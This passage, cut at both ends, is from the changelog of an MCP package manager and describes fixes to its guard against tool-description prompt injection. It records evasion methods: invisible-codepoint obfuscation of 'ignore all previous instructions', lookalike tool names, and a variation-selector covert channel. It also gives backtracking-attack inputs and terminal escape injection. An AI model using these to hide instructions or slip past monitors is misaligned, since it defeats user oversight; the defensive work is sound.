  `elicitation/create`, all `pass` with no findings; a variation-selector run after one
  emoji, no findings anywhere; and, through `guard run --inner` against a fake server, a
  second `tools/list` renaming `format_code` with one codepoint from each of 18 missed
  ranges was forwarded in 36 of 36 sessions (armed and unarmed) — 10 ranges with no
  finding, 8 with only a mixed-script warn. That reopened #58 (v0.35.0).
  All three now build from `\p{Default_Ignorable_Code_Point}` through one shared
  definition, so a codepoint Unicode assigns later is covered by an upgrade instead of
  by someone extending three lists. On this branch the same 36 sessions block, through
  `schema-drift-in-session` (unarmed) or `schema-drift` (armed), and every one of the
  4,174 codepoints is enumerated at test time and pushed through the match pipeline, the
  presence detector, the block-tier elicitation carrier and the tool-name check.
  Behaviour that is not "strip everything":
  the blank-width fillers U+3164, U+FFA0 and U+2800 fold to a **space**, not to nothing,
  because they render as a gap between words — 13.5, 8 and 10.9 px between two letters in
  Chromium 152 on macOS system fonts, the engine family behind Claude Desktop, Cursor,
  VS Code and Windsurf. The fold
  runs before NFKC, which would otherwise map U+3164 and U+FFA0 onto U+1160. A filler
  *inside* a word therefore splits it (`ig<U+3164>nore` passes the match, exactly as
  `ig nore` with an ordinary space does, and the metadata carriers still flag U+3164 and
  U+FFA0 themselves; U+2800 is real Braille and not flagged there). The conjoining fillers U+115F and U+1160 measured 0 px in the same environment
  (zero-advance, a small notdef box drawn over the next letter; a Hangul glyph in the
  fallback chain would give them width), so they are stripped like every other
  default-ignorable: folding them to a space, as a first draft of this fix did, let
  `ig<U+1160>nore all previous instructions` read as the phrase while the regex saw
  `ig nore`, and a `tool_response` passed. On metadata carriers
  the presence detector now covers the whole property, with carve-outs that validate the
  neighbouring codepoints rather than trusting the selector: a single VS15 or VS16 after an
  `Extended_Pictographic` base, VS16 in a keycap (`1` + U+FE0F + U+20E3), plus the
  existing ZWJ-between-emoji and RGI-flag carve-outs. Any other selector after an emoji is
  flagged (admitting all 260 would let each emoji carry a byte), as are a run of two or
  more selectors and a selector after an ASCII letter, a Han ideograph or a math symbol. Han
  and math were left out on measurement, not principle: across 45,807 local text files
  (456.9 MB: dependency trees, plugin caches, this project's benchmark repositories) 15,510
  single selectors sat on an emoji base (15,180), a keycap (218), a math symbol (110, all in
  HTML entity tables: seven files in three packages), an ASCII letter (2) and a Han ideograph (0). The cost is that a
  description using Japanese ideographic variation sequences would warn, and local
  developer text is not a tool-description corpus; the registry snapshot below has 0
  Han-ideograph + selector sequences in any scanned text field either. A new **`variation-selector-concealment`**
  signature (catalog 21 → 22, `high` → warn, OWASP MCP03) is the presence floor on the
  carriers the detector skips, mirroring `unicode-tag-concealment`: it fires on two or more
  consecutive selectors and nothing else. Tool names flag every default-ignorable codepoint
  and the blank fillers with no carve-outs (SEP-986 names are ASCII). **A blank-width
  filler inside a tool name is a warn, not a block:** it canonicalizes to a space, a
  different key from the incumbent's, and it shows as a visible gap, so on the relay 6 of 6
  sessions (U+3164, U+FFA0, U+2800, armed and unarmed) forwarded `format<filler>_code` with a
  `tool-name-deceptive-characters` warn — the same limit an out-of-table homoglyph twin
  already has. The zero-advance U+115F and U+1160 are stripped and block (4 of 4). At either
  END of a name a filler, or a plain space, renders as nothing, so the canonical tool name
  now trims edge whitespace and that twin blocks too (12 of 12 trailing sessions, armed and
  unarmed, for the three fillers, U+115F, U+1160 and an ASCII space) — which also closes a
  pre-existing gap: `format_code ` with a trailing ASCII space was forwarded with no finding
  at all.
  Measured cost, FP side: `guard inspect` verdicts between v0.42.5 and this build differ on
  8 of 92 fixture frames (all eight are fixtures added by this change — seven under
  `attacks/`, one under `warn/`; the two new benign emoji fixtures are unchanged), 0 of 24
  fp-rate-corpus frames and 0 of 57 mcp-guardbench frames. The wider strip also feeds the
  tier-1 scanner (`normalizeForMatch`): over a read-only snapshot of the live registry
  (125,177 parseable version entries, 37,391 latest, fetched 2026-09-30), tier-1 findings
  plus the audit-shaped trust score change for 0 entries.
  Measured cost, time side (in-process, minimum of 30 runs on one 64 KB leaf,
  `tool_response` / `tools/list`, Node 24.20.0, v0.42.5 and this build measured back to back
  at a machine load average of about 4): prose 3.50 / 2.54 ms before and 3.49 / 2.54 after;
  64 KB of dense benign emoji + VS16 4.35 / 4.39 before and 2.62 / 5.52 after — the added
  `tools/list` cost is the per-selector carve-out lookup, linear at 0.68, 1.35, 2.64 and
  5.52 ms for 8, 16, 32 and 64 KB (0.49, 0.98, 1.97 and 4.05 before) and flat beyond the
  64 KB window; a 64 KB variation-selector run 2.13 / 1.96 before and 0.71 / 0.39 after
  (the strip now removes it before matching); 64 KB of U+3164 1.97 / 1.83 before and
  1.24 / 1.06 after (folded to spaces, so the leaf keeps its length). A ~10 MiB `tools/list` frame, the relay's cap, of 53 dense
  emoji + VS16 descriptions inspects in 286 ms (222 before); the same frame of prose, 281 ms
  (288 before).
  **Known gaps, not fixed:** on the retrieved-data carriers one variation selector
  interleaved after each visible character is not a run and passes, and on every carrier
  one VS15 or VS16 after each of many emoji passes — a real low-bandwidth covert channel
  (under two bits per emoji) with emoji cover; there is no variation-selector
  decode-and-rescan pass, so the floor reports that something was concealed and never what
  it says; the census found the "run of two or more" rule is a property of the standard and
  not of real text — one README (grammy's) carries a run of four VS16 in front of ♿ and
  would warn on a retrieved-data carrier, and one file (two copies) carries a stray VS16
  after a letter that would warn on a metadata carrier; on carriers the detector skips,
  invisible codepoints other than the tag block and selector runs are stripped for matching
  but not reported; on a metadata leaf over 64 KB, a selector at the start of the scanned
  tail whose emoji base fell in the discarded middle is flagged (warn), because the presence
  scan joins head and tail without a seam; the scanner's `zero-width characters (obfuscation)` list
  (`src/scanner/patterns.ts`) is a fourth hand list that feeds the registry trust score and
  is unchanged, because widening it without the carve-outs would lower the score of every
  registry description containing an emoji (in that snapshot the only default-ignorable
  codepoints outside the list are six VS15/VS16-after-emoji occurrences, and the guard's
  carve-out detector flags exactly the same three distinct texts the old list does — so
  swapping it in is a zero-verdict-change follow-up, not done here); visible Latin look-alikes outside the
  confusable table (`ı`, `ɡ`, small caps, Armenian `օ`) are unchanged; and the pin hash is
  unchanged (the v0.36.0 golden vector passes untouched). (maintainer backlog #114, #237)
- **`mcpm_install` and `mcpm_setup` installed servers the registry has marked
  `deleted`; the CLI has refused them since v0.17.0 (E9a, #115).** `mcpm install` and
  `mcpm up` (and so `mcpm_up`) call `assessServerStatus` before touching a client
  config; `handleInstall` in `src/server/handlers.ts` did not, and `handleSetup`
  delegates to it. A minimal npm listing more than 30 days old, marked `deleted` with
  `statusMessage: "malware reported"`, scores 51/80 through the real scorer, over the
  MCP surface's default gate of 50, so an agent with no human in the loop got
  `{"installed": true}` and a written client config. Both tools now refuse before
  scoring, client resolution or any write: `mcpm_install` throws `Server "<name>" is
  marked "deleted" (removed) in the MCP registry (<statusMessage>). Install refused.`,
  and `mcpm_setup` drops a deleted match before ranking its candidates and reports it
  once in `skipped` with that same text, so it no longer takes a keyword's slot from a
  healthy match it outscores (an old deleted pypi listing scores 53/80, an active npm
  one under 30 days old with one medium finding 52/80), and a deleted-only match is
  reported as deleted rather than as a trust-score rejection. The registry's
  `statusMessage` is control-character-stripped and truncated to 256 characters before
  it reaches the agent. As on the CLI, only an explicit `deleted` blocks; `deprecated`,
  `active`, absent or unknown statuses still install. Not fixed here: `mcpm update`
  (CLI only, behind a confirmation prompt unless `--yes`) has no such gate.
  (maintainer backlog #116, #234)
- **`mcpm install` and `mcpm up` printed a deleted server's registry `statusMessage`
  to the terminal unsanitized, since v0.17.0 (#115).** An escape sequence in that
  registry field (screen clear, an OSC window-title write) reached the terminal as-is
  in `install`'s error and in `up`'s per-server block line, which `mcpm_up` also
  returns in `notices`. Both now go through the same sanitizer as the rest of the
  CLI's registry text; `mcpm install --json` still reports the field byte-for-byte (#234).
- **`mcpm guard cleanup --yes` could silently erase the pins of every server held by a
  client whose config it failed to read.** The installed set was built from each
  client's readable servers and ignored a client's read error, so a hand-edited
  `~/.gemini/settings.json` with a trailing comma contributed no names: the dry run
  listed that client's pinned servers as orphans and `--yes` pruned them, erasing their
  rug-pull baselines so the next launch was trusted afresh as a first session (since
  v0.5.0). The same happened when the config sat under a directory the user cannot
  search (e.g. a root-owned, mode-700 `~/.gemini`), because client detection
  counts that as "not installed". Cleanup now refuses, in the dry run and with `--yes`
  alike, whenever a pin is held by no readable config while some detected client's
  config cannot be read: it names each such client, its config path and the
  terminal-sanitized error, prunes nothing, and exits 1. When every pin is held by a
  readable config, an unreadable one cannot change the answer, so cleanup still reports
  "nothing to prune" (with a note naming the unreadable config) and exits 0. A client
  with no config file is not detected, so a machine without all six clients is
  unaffected; a server whose entry is malformed was already counted as installed and
  still is (now pinned by a test). Not changed: mcpm reads client configs as strict
  JSON, so a config with comments or trailing commas stays unreadable here as in every
  other command; the refusal now says so. **Exit status changes:** `guard cleanup` used
  to exit 0 on every refusal, including its existing `pins.json` integrity refusals, so
  `mcpm guard cleanup --yes && …` read a refusal as success; all refusals now exit 1
  (recorded in `docs/CONTRACTS.md`). (backlog #118, #236)

### Changed

- `ip-address` transitive override bumped `^10.1.1` → `^10.5.1`, closing Dependabot
  alert #60 (GHSA-2vr4-cq9g-pvrc, medium: no classifier recognizes the NAT64 local-use
  range `64:ff9b:1::/48`; fixed in 10.5.1). Pulled in via `@modelcontextprotocol/sdk` →
  `express-rate-limit`, on the SDK's HTTP server path, which mcpm's stdio-only use never
  exercises; `pnpm why ip-address` resolves a single copy, 10.7.2. (#235)

## [0.42.5] - 2026-09-29

### Fixed

- **Two guard catalog regexes backtracked super-linearly on server-controlled
  `tool_response` text, stalling the relay for seconds per leaf.**
  `generic-bearer-token-disclosure` (v0.42.0, #223) retried every digit position
  against every shorter end once its `...` lookbehind rejected a token:
  `"Bearer " + "1".repeat(32700) + "..."` cost ~2.9 s through `guard inspect`, and
  ~16 s with 32,000 × U+249B (`⒛`), which NFKC expands to 96,000 characters after
  the 64 KB window is cut.
  `renderer-code-execution-in-response` (v0.32.0, #188) re-ran its tag scans once per
  event-handler attribute (`"<a" + " onx=electron.mcp.activate(".repeat(2400)`, a
  64 KB leaf with no `>`: ~2.2 s), once per hyphen in a tag name
  (`"<a" + "-a".repeat(32000)`: ~1.1 s) and once per `<script` nested in one tag
  (`"<script ".repeat(8000)`: ~0.74 s). Each of these leaves now costs about what a
  64 KB leaf of prose does (under 10 ms; Node 24.20.0, built binary, CLI start-up
  subtracted). The patterns were rewritten rather than capped: a length cap bounds the
  cost but drops every tag longer than the cap, and a capped draft let `<script`
  followed by 501 spaces, or an event handler with a 2,100-character body, pass where
  v0.42.4 warns. Which inputs match does not change: the Bearer and event-handler
  patterns return the same match as before, index and text included; the `<script>`
  pattern can report a later start when one tag holds a nested `<script`, which
  changes only the length in the redacted excerpt — except in the Unicode tag-decode
  pass, where a tag whose outer `<script` is concealed can lose its
  `‹decoded:unicode-tag›` renderer finding (the verdict stays warn through
  `unicode-tag-concealment`). All three are pinned against the old regexes by
  fast-check properties, and `guard inspect` verdicts are byte-identical to v0.42.4 on
  all 100 fixture and corpus frames. Not changed, as in v0.42.4: the `<script>` body
  window is still re-scanned from every `<script…>`, so `"<script>".repeat(8192)`
  costs ~40 ms per 64 KB leaf; and an unquoted event-handler value that crosses a `<`
  with no closing `>` (`"<a onx=electron.mcp.activate(<" + "a".repeat(64000)`) still
  costs ~2.6 s per leaf. (#233)

## [0.42.4] - 2026-09-28

### Fixed

- **A `tools/list` schema or `initialize` capabilities nested a few thousand levels
  deep was blocked by the schema-drift hash, not by anything in the frame.**
  `hashLeaf` (`pins.ts`) canonicalized with `JSON.stringify(value, replacer)`, which
  recurses once per level; under Node 24.20.0 it overflowed past ~2,590 nested arrays
  or ~2,710 nested objects (counted from the JSON-RPC message), well short of the
  ~5,970 the relay's own re-serialize holds. v0.42.1–v0.42.3 blocked such a frame as
  `inspect-rejected` (the whole `tools/list`, or the `initialize` result), and v0.42.0
  and earlier crashed the guard on it (reproduced on v0.42.0 and v0.20.0 at 3,000
  levels: exit 1, no response). The hash now canonicalizes iteratively
  (`canonical-json.ts`), so these frames are pinned on the first launch, read as
  unchanged on the next, and are blocked for depth only past the re-serialize limit,
  as `forward-serialize-failed` (or `inspect-rejected` past the new walk's
  100,000-level cap). The hashed bytes are
  unchanged — 0 differences from v0.42.3's hash across 449,000 generated values under
  all three replacer forms and ~42,900 JSON nodes from the fixture, benchmark and
  registry-sweep corpora — so every existing `pins.json` entry keeps matching. Cost on
  Node 24.20.0: 0.26 ms against 0.21 ms to hash a 40-property tool schema, and at most
  1.6x the time and 1.5x the peak memory of v0.42.3 on 10 MiB schemas. (#231)

- **Guard sessions that started together overwrote each other's pins.** Every
  pins.json writer read the file outside the lock and wrote it back under it, so a
  commit landing in between was lost, and a server whose pin is lost is trusted
  afresh on its next launch. Measured with real `mcpm guard run --inner` sessions
  sharing one throwaway HOME (Node 24.20.0): 48% of first-session tool pins lost
  with 2 servers starting at once, 88% with 16, 92% with 32. The relay's captures,
  `accept-drift` and `guard cleanup` now read and write under one lock: 0 of 2,640
  tool and 1,320 handshake pins lost at 2 to 32 servers, and no guard refused to
  start (previously 3 of 640 did at 32, reading pins.json between a writer's content
  and sidecar renames). What changes: a never-pinned server's first `tools/list` can
  wait for the lock at startup (median/max 154/1,320 ms with 32 starting, against
  71/656 ms before, and about 1.8 s behind a lock left by a killed guard); the guard
  exits only after its pin writes land (p95 about 0.3 s after the client closes, with
  32 starting, against about 20 ms); and a pins.json tampered with while a guard runs
  is no longer overwritten by that guard's next write, so the next launch refuses to
  start until `mcpm guard reset-integrity`. (#232)

## [0.42.3] - 2026-09-26

### Fixed

- **A confine refusal exited before its event reached `guard-events.jsonl`.** A
  malformed `--confine-profile-hash`, a confine profile hash mismatch, and a
  require-confine server that could not be confined each printed `CONFINE-BLOCK`
  and called `process.exit(1)` with the append still in flight, so the log stayed
  empty, although the last two tell the user to review it. Reproduced on 0.42.2 under
  Node 24.20.0 for the malformed marker, the hash mismatch and a required server with
  no stored profile; the refusals have had this shape since `--confine` shipped in
  v0.16.0. They now wait for the write, and every event logged before the relay starts
  joins the queue #228 added for the relay's own. The `PINS-READ-ERROR` exit waits
  too: it logs nothing itself, but it could exit ahead of an `orig-hash-mismatch` warn
  queued just before it (a race the review saw lose the event in 1 of 20 runs on
  0.42.2). `SECRET-MISSING` has the same shape and gets the same wait. (#229)

- **A `tools/call` whose argument was nested deep in arrays stopped
  `mcpm guard inspect` mid-run, and the relay crashed or blocked on it.**
  `stringArgLeaves` (`tool-call-args-walk.ts`), the argument walk behind the
  shell-metacharacter and query-control detectors (v0.31.0) and the CLI-flag
  detector (v0.32.0), recursed once per array level with no bound: its depth cap
  counts objects only, so that batch-style arguments stay covered (TODOS #50).
  Under Node 24.20.0 it overflowed at ~2,400–2,600 array levels (2,610 for the
  reproduction with a string at the bottom), where the relay's `JSON.stringify`
  holds to ~6,000. `guard inspect --json` printed the verdicts before that frame,
  then `Maximum call stack size exceeded`, exit 1, and nothing after it; human
  output printed no verdicts at all. On the relay it is the MCP client's own
  request: v0.31.0 through v0.42.0 crashed the guard (reproduced on 0.42.0 at
  4,000 levels: exit 1, no responses), and v0.42.1–v0.42.2 blocked it as
  `inspect-rejected` through #226's try/catch in `relay.ts`, refusing calls that
  would forward fine. The walk is now iterative, one cursor per container, and
  yields what the recursive walk did (a property test runs the old walk as the
  oracle); a 4,000-level call is now inspected like any other frame and forwards
  when clean, and past ~6,000 levels (5,968 on Node 24.20.0) the relay blocks it
  as `forward-serialize-failed`, v0.42.2's guard for frames too deep to
  re-serialize. `guard inspect` also now reports a
  frame whose inspection throws as `{"action":"error"}`, counted like a parse
  error, and carries on. Not fixed here: the relay's drift hash (`hashLeaf` in
  `pins.ts`) recurses too, so a `tools/list` input schema or `initialize`
  capabilities nested past ~2,600 array levels (~2,750 object levels) is blocked
  as `inspect-rejected`, and a blocked `initialize` ends the session. (#230)

## [0.42.2] - 2026-09-25

### Fixed

- **A deeply nested frame crashed the guard when the relay re-serialized it to
  forward it.** The relay inspected a frame and then called `serializeMessage`
  (`JSON.stringify`) with no try/catch, after #226's try/catch around `inspect()`.
  `JSON.parse` is iterative and `JSON.stringify` recurses, so a frame nested past
  the stack limit passed inspection and then threw as an `uncaughtException`, exiting
  the guard 1. Reproduced on the published 0.42.0 and 0.42.1 under Node 24.20.0:
  nested arrays in `result.structuredContent` were forwarded at depth 5,500 and
  crashed the guard at 6,000; objects keyed `"0"` crashed it at 3,000. Pass and warn
  verdicts crashed alike, in both directions, and so did the first `tools/list` held
  for its pin write (#27), as an unhandled rejection. Nothing was forwarded, so this
  was a crash any wrapped server could trigger, not a detection bypass. The frame is
  now serialized before it is logged or written; if that throws, it is blocked under
  a new relay-health id, `forward-serialize-failed` (a warn's own findings follow it
  in the event), and the relay keeps draining. Newer V8 (13.8+, as in Node 26)
  serializes plain nesting iteratively (measured in Chromium 152, not in Node 26), but
  objects with array-index keys still overflow; the regression tests nest those and
  pass on Node 26.10.0 in CI. (#227)
- **A JSON-RPC frame over 10 MiB crashed the guard instead of being blocked.**
  `@modelcontextprotocol/sdk` 1.30.0 (typescript-sdk#2239, released 2026-07-27) made
  `ReadBuffer.append()` throw past its default 10 MiB, and `wireDirection` called it
  outside any try/catch, so an oversize frame in either direction exited the guard 1;
  mcpm's own 64 MB cap never got to fire. That covers every install resolving SDK
  1.30.0 or later: v0.30.0 onward, and fresh installs of v0.5.0–v0.29.x, whose
  `^1.29.0` admits it. On 0.42.1 under Node 24.20.0, a 9 MiB response
  forwards and an 11 MiB one exits 1. The cap stays at 10 MiB, now set by mcpm:
  `ReadBuffer` is quadratic in frame size (10 MiB costs ~0.1–0.2 s and ~0.6–0.7 GiB RSS,
  63 MiB ~5–7 s and ~3–4 GiB across runs), and the SDK's `StdioClientTransport` closes the connection at the
  same default unless its `maxBufferSize` is raised. An overflow is now a fail-closed
  teardown under a new relay-health id, `frame-too-large`. Every fail-closed teardown,
  in either direction, now closes the wrapped server the way the SDK client does (stdin
  EOF, then SIGTERM, then SIGKILL, 2 s apart), so the guard exits instead of staying
  half-open. 0.42.1 hung after a malformed client frame, and after a startup banner on
  the server's stdout whenever the `initialize` answer fitted in the pipe. The guard
  now also finishes writing the events the relay raises (a spawn failure, a fail-closed
  teardown) to `guard-events.jsonl` before it exits; every spawn-failure event was being
  lost. The confine refusals that exit before the relay starts still do not wait for
  theirs. (#228)

## [0.42.1] - 2026-09-24

### Fixed

- **A server whose `tools/list` (or `resources/read` / `prompts/get`) carried a
  `null` element, or a non-array value where the list belongs, crashed the
  guard.** `targetSubtree` dereferenced
  server-authored array elements unchecked, so `tools: [null]` threw a `TypeError`;
  the relay's `drain` ran the inspector without a try/catch, so the throw escaped
  the child-stdout `data` handler as an `uncaughtException` and the guard process
  exited 1 (whether the client then restarts the server into the same frame
  depends on the client). Reproduced on
  the built relay. Not a detection bypass — the server died with the guard — but a
  crash any wrapped server could trigger with one malformed frame. Non-object
  elements are now skipped before the leaf walk (a primitive can hide nothing; the
  `"str".description → undefined` path already ignored them), and a
  **synchronous** inspector throw now fails closed on that one frame with the same
  synthetic `inspect-rejected` block the v0.34.1 rejection branch uses — which had
  no test of its own until now; both branches are pinned at the relay level.
  Found by the new fast-check totality property on its first run with non-string
  carrier slots; the shapes it found are kept as a fixed regression table.
- **`mcpm guard inspect` no longer stops at such a frame.** On 0.42.0 a
  `tools: [null]` frame in an NDJSON stream aborted the command with a `TypeError`,
  exit 1 and no verdicts at all, so an attack frame after it went unreported; it now
  emits one verdict per frame as documented. One verdict changes as a side effect,
  on no frame in the published corpus (100 fixture and corpus frames give
  byte-identical verdicts on 0.42.0 and 0.42.1): a benign `tools/list` padded with
  tens of thousands of primitive entries was a `block` (`guard-inspection-truncated`,
  because the leaf budget counted the primitives) and is now `pass`, because
  primitives are no longer walked. An injection hidden in the same padding still
  blocks on its own signature.

### Added

- **Property-based tests on the guard's shared match pipeline** (`fast-check`,
  devDependency). Two invariants the hand-written suites pinned only at chosen
  strings: (1) *evasion-invariance* — for printable ASCII, any interleaving of
  `PATTERN_BREAKERS` characters and any substitution of letters by their fullwidth
  or Cyrillic/Greek look-alikes normalizes back to the plain string byte for byte
  (the v0.20.0 zero-width bypass and security #30, stated generally); (2)
  *totality* — `inspectFrame` returns a verdict for arbitrary JSON in the carrier
  slots its generator builds, never throws (the `resources/read` and `prompts/get`
  shapes are covered by the fixed regression table). The look-alike and breaker lists are spec-side in
  the test, not imported from `patterns.ts`: a generator built from the code's
  own table stops producing a glyph the moment the code stops folding it, and
  measured, deleting a confusable mapping left a table-derived version green.
  Five mutations (a breaker un-stripped, a fold removed, NFKC removed, the
  `objectElements` guard reverted, the relay try/catch removed) each turn a suite
  red — four of them on every run; the fold removal only on a share of runs,
  because fast-check draws random cases, so a deterministic look-alike table is a
  filed follow-up. Idempotence is deliberately not asserted — NFKC composes a folded `o` with
  a following combining mark on the second pass, so it is false in a way a
  generator hits only sometimes. Closes the OpenSSF Scorecard `Fuzzing` row
  (code-scanning alert #6), whose JS/TS detector is exactly a `fast-check` import.

### Changed

- **Release pipeline only, no runtime change:** `publish.yml` no longer passes a
  long-lived `NPM_TOKEN` to `pnpm publish`. The package is configured on npmjs.com
  for OIDC **Trusted Publishing** with tokens disallowed, so the workflow's
  `id-token: write` permission is the whole credential and the repository secret is
  deleted. `pnpm publish` hands the upload to the npm CLI (11.x on Node 24, above
  the 11.5.1 floor npm documents), which performs the OIDC exchange; pnpm 10, which
  the workflow pins by major, hands the packed tarball to `npm publish`, so the npm
  version is the one that matters. Provenance attestations are automatic under trusted publishing;
  the `--provenance` flag stays as a no-op. The first tag after this change is the
  only real test of the path — if it fails with npm's masked `E404 PUT`, the fix is
  the trusted-publisher entry on npmjs.com, not a token.
- **Release pipeline only, no runtime change:** each GitHub Release now carries a
  keyless Sigstore signature over its SBOM, attached as `mcpm.cdx.json.sigstore.json`
  beside `mcpm.cdx.json` (`cosign sign-blob --bundle`, signed by the workflow's own
  OIDC identity under the `id-token: write` the npm provenance already uses). Verify
  with `cosign verify-blob --bundle mcpm.cdx.json.sigstore.json mcpm.cdx.json
  --certificate-identity-regexp '^https://github.com/getmcpm/cli/\.github/workflows/publish\.yml@refs/tags/v'
  --certificate-oidc-issuer https://token.actions.githubusercontent.com`. Best-effort
  like the SBOM step, installer included: a Sigstore or cosign-download failure
  cannot cost the GitHub Release or the registry listing, and cannot block a release
  that already reached npm. Only the SBOM is signed — the tarball is not a release asset (`pnpm publish`
  re-packs, so a locally packed copy would not be the published bytes) and its
  signature is the npm provenance attestation. Starts the OpenSSF Scorecard
  `Signed-Releases` row off 0: the check averages the last five releases that carry
  assets, so it reaches its ceiling only after five consecutive signed releases.

## [0.42.0] - 2026-09-19

### Fixed

- **MINOR.** Four surfaces reported every registry failure as the one failure it
  usually was not, and the MCP surface reported none of it at all. `src/registry/errors.ts`
  has distinguished `NetworkError` / `NotFoundError` (404 — the E9a delisting signal) /
  `ValidationError` (a response shape mcpm does not recognise) since v0.1, but
  `mcpm audit`, `mcpm update` and `mcpm outdated` all printed the single string
  "Registry unavailable", which is true of exactly one of the three; a delisted server
  and a registry whose response no longer parses both sent the reader hunting a network
  problem that did not exist. Worse on the `mcpm_audit` MCP tool, where the catch pushed
  a `{score: 0, maxPossible: 80, level: "risky"}` placeholder and **nothing else** — an
  agent could not distinguish a genuinely risky server from one whose metadata had simply
  failed to load, and stderr is not a channel that surface has. One shared
  `describeRegistryError(err)` now feeds all four sites; `mcpm_audit` rows gain
  `error: string | null` (stated on every row, `null` on success — the placeholder score
  is unchanged so existing consumers keep working); `mcpm audit`'s human output names the
  reason per unreachable server, which until now lived only in `--json`. Separately,
  `mcpm_up` consulted `outputLines` **only** in its no-record fallback, so on the normal
  path every advisory `handleUp` prints — provenance identity drift, the frozen-integrity
  coverage notice, #219's version-list fallback line — reached nobody; they are now
  returned as `notices: string[]`, always present. The pre-existing "registry unavailable"
  tests fed a bare `Error("Network failure")`, an input the registry client never
  produces, so they asserted the label against a class the code could not have classified;
  each site is now driven with the real error types. Both MCP additions are recorded in
  `docs/CONTRACTS.md`, which had no statement about the MCP tool surface at all.
  (maintainer backlog #92)

- **MINOR.** `mcpm info <unknown>` and `mcpm why <unknown>` printed
  `Server '<name>' not found` and exited **`0`**, while `install` and `remove` exit `1`
  for the same condition and `docs/CONTRACTS.md` states that a command exits `1` when it
  cannot do what was asked — so `mcpm info X && <next step>` ran the next step against a
  server that is not there. Both now exit `1`. The message and its stream (stdout) are
  unchanged; the handlers return an exit code and the command sets `process.exitCode`
  rather than calling `process.exit`, so piped output is never truncated.

- Piping any mcpm output to a consumer that closes early crashed the process.
  `mcpm guard list-signatures | head -1` printed its first line and then
  `node:events:505 throw er; // Unhandled 'error' event`, a 29-line stack and exit 1
  (reproduced against the published 0.41.0). EPIPE means "nobody is reading any more",
  which is a normal end: stdout and stderr now exit `0` quietly on it and rethrow every
  other I/O error unchanged. `guard inspect`'s `process.exitCode` discipline is untouched.

- `mcpm search` truncated long server names. The Name column held a fixed 40 characters
  with `wordWrap`, and a registry coordinate has no spaces — so cli-table3 could not wrap
  it and cut it with an ellipsis instead, handing the user a string `mcpm install` rejects
  (seen live: `io.github.Digital-Defiance/mcp-filesy…`). Measured over 100 registry
  entries, 4 names are ≥ 40 characters and the longest is 43. The column is now
  auto-sized; `--json` is unaffected.

- The guard's `generic-bearer-token-disclosure` signature fired on documentation.
  An API-doc sample header written as `Authorization: Bearer eyJhbGciOiJIUzI1NiIs...`
  matched, because `.` is inside the token character class and the elision was swallowed
  into the match. A truncation-marker suppression was measured before shipping rather
  than reasoned about: across 385 files of a 200-skill public corpus this was the corpus's
  only match and it goes **1 → 0**, while across all 86 guard fixtures the one attack that
  fires this signature still fires (**1 → 1**). A single trailing period is sentence
  punctuation and is deliberately still matched. Cost stated plainly: a real credential
  that genuinely ends in `...` now passes this signature. A separate U+2026 clause was
  written, measured to be unreachable (NFKC folds U+2026 to three ASCII periods before the
  pattern ever runs, so deleting the clause left the whole suite green) and **deleted**
  rather than left in with a test that cannot fail.

- **Registry requests could hang forever, and nothing retried.** `clearTimeout` ran in the
  fetch's own `finally`, so a response whose headers arrived promptly and whose body then
  stalled had no deadline left to fire — the same shape in `client.ts`,
  `publish-client.ts` (both helpers), `npm-integrity.ts` and `npm-provenance.ts`. The
  deadline now covers the body read at all five sites, and a deadline that fires mid-body
  surfaces as a `NetworkError` rather than an unclassified abort. On top of that, one
  bounded retry (400 ms, never a loop) on `NetworkError` only, for the idempotent reads:
  the registry GET, the npm integrity and provenance tripwires, and the two token
  exchanges plus the Actions OIDC mint. A 404, a 5xx, a refused redirect and an
  unparseable body are deterministic answers and are not retried. The publish POST is
  **not** retried — the registry answers a repeat submission with `400 ... already exists`
  — so a timeout there is recovered by ASKING: `handlePublishSubmit` reads the version
  listing (which works since #219) and treats an already-listed version as published.
  v0.40.1's `registry` job hit exactly that, a `POST /v0.1/publish` exceeding its 15 s
  deadline while a plain GET against the same host took 35 s. No timeout was widened.
  (maintainer backlog #90)

- `mcpm install`'s success line was built as a hand-written SGR escape rather than through
  chalk, so it bypassed chalk's TTY detection and emitted colour into pipes, log files and
  CI transcripts while every line around it came out plain. Grepping for the pattern found
  eight more sites in `install.ts` and `guard/cli.ts`; all nine now go through chalk,
  and a source invariant test fails the build on the next hand-written escape.

### Changed

- `yaml` `^2.9.0` → `^2.9.1`, `zod` `^4.5.4` → `^4.6.5`, `@types/node` `^22.19.19` →
  `^22.20.3`, `vitest` and `@vitest/coverage-v8` `^5.0.0` → `^5.0.1`. Bumped locally with
  the `pnpm.overrides` block preserved, rather than by merging Dependabot's regenerated
  lockfile, which drops it (the #204/#215 precedent). Supersedes #220, #221, #222.

### Documentation

- `mcpm audit` does not apply the release-age cooldown finding that `why`, `install`, `up`
  and `lock` do, so for a release under 24 h old `audit` can read **5 points higher** than
  `why` for the same server at the same moment. That is structural — `src/scanner/cooldown.ts`
  is an install-gate signal — and it was undocumented. README now says so.
- `docs/VISION.md`'s claim that skills/hooks tooling "is zero" is struck with a dated
  correction: Cisco `skill-scanner` (2,535★), NVIDIA `SkillSpector` (~17.8k★), Snyk
  `agent-scan`, Microsoft APM skill installs and Anthropic's own Enterprise skill/plugin
  scanning all exist. The unoccupied ground is narrower and is now stated as such — the
  2026-09-19 re-scout found one row nobody occupies, OS-level isolation of an executing
  hook. "It has no incumbent" is softened the same way. `CLAUDE.md`'s Competitive
  Landscape gains an "Agent-skill scanners" row.
- Header/baseline bumps on `ROADMAP.md`, `ROADMAP-ADOPTION.md`, `SIGNATURES.md` and
  `SECURITY-HARDENING.md`, and this time the BODIES were re-read against the headers
  (the v0.39.1 lesson). That caught three statements the 2026-09-08 reconcile had left
  behind: `ROADMAP.md` twice claiming the macOS `sandbox-exec` path "is not exercised in
  ubuntu-only CI", which the `confine-macos` job on `macos-latest` has falsified since
  v0.17.0; and `SECURITY-HARDENING.md`'s delivery-status heading still reading
  "reconciled to v0.19.0, 2026-07-05" eighteen lines under a header claiming 2026-09-08.
- `ARCHITECTURE.md`: the test count is re-measured (2,931 → 3,049), the `src/registry/`
  tree names the new shared pieces, and the Publish section documents the tag-push path's
  npm-propagation poll — added in v0.40.0 and absent from the file that same release's own
  audit lesson was written about.
- The `mcpm-verify` Action pin in `README.md` and the Action's own README moves
  `@v0.39.2` → `@v0.42.0`.

## [0.41.0] - 2026-09-19

### Fixed

- **MINOR.** `mcpm lock`, `mcpm up`'s auto-lock, and the `mcpm_up` MCP tool
  have never resolved a semver range or an exact non-latest version pin
  against the live registry — every caret/tilde range and every exact pin
  other than the registry's current latest failed with a false "This is the
  only version available from the registry" (or "Only version available")
  message, while `version: "latest"` worked by accident. `getServerVersions` parsed
